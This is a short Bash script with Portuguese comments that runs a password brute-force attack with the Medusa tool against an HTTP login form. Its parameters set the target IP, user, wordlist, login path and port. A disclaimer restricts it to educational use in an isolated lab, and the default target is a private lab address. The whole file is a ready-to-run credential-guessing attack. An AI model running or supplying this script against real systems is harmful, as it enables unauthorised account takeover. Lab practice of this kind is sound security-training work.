#!/usr/bin/env bash
#
# http_bruteforce.sh
# -----------------------------------------------------------------------------
# Simulação de ataque de força bruta contra formulário de login HTTP (painel
# web) usando Medusa.
#
# ⚠️  USO EXCLUSIVAMENTE EDUCACIONAL / LABORATÓRIO ISOLADO.
#     Nunca execute contra sistemas de terceiros sem autorização explícita.
#     Lei nº 12.737/2012 (Lei Carolina Dieckmann) e Marco Civil da Internet.
# -----------------------------------------------------------------------------
set -euo pipefail

# --- Parâmetros (ajuste conforme seu laboratório) ---------------------------
TARGET_IP="${1:-192.168.56.101}"            # IP da máquina-alvo (VM de lab)
USER="${2:-admin}"                           # Usuário a testar
WORDLIST="${3:-wordlist/passwords.txt}"      # Caminho da wordlist
LOGIN_PATH="${4:-/login.php}"                # Caminho do formulário de login
PORT="${5:-80}"                              # Porta do serviço HTTP

# --- Verificações básicas ---------------------------------------------------
if ! command -v medusa >/dev/null 2>&1; then
    echo "[!] Medusa não encontrado. Instale com: sudo apt install medusa -y"
    exit 1
fi

if [[ ! -f "${WORDLIST}" ]]; then
    echo "[!] Wordlist não encontrada: ${WORDLIST}"
    exit 1
fi

# --- Execução ----------------------------------------------------------------
echo "[*] Alvo .......: ${TARGET_IP}:${PORT}${LOGIN_PATH}"
echo "[*] Usuário ....: ${USER}"
echo "[*] Wordlist ...: ${WORDLIST}"
echo "[*] Protocolo ..: HTTP (painel web)"
echo "[*] Iniciando ataque de força bruta (ambiente de laboratório)..."
echo

# -h  host alvo         -u  usuário          -P  arquivo de senhas
# -M  módulo (http)     -n  porta            -t  threads paralelas
# -m  parâmetros do módulo (DIR: caminho do formulário de login)
# -f  para no primeiro par válido encontrado
medusa \
    -h "${TARGET_IP}" \
    -u "${USER}" \
    -P "${WORDLIST}" \
    -M http \
    -n "${PORT}" \
    -m "DIR:${LOGIN_PATH}" \
    -t 4 \
    -f

echo
echo "[*] Execução finalizada."
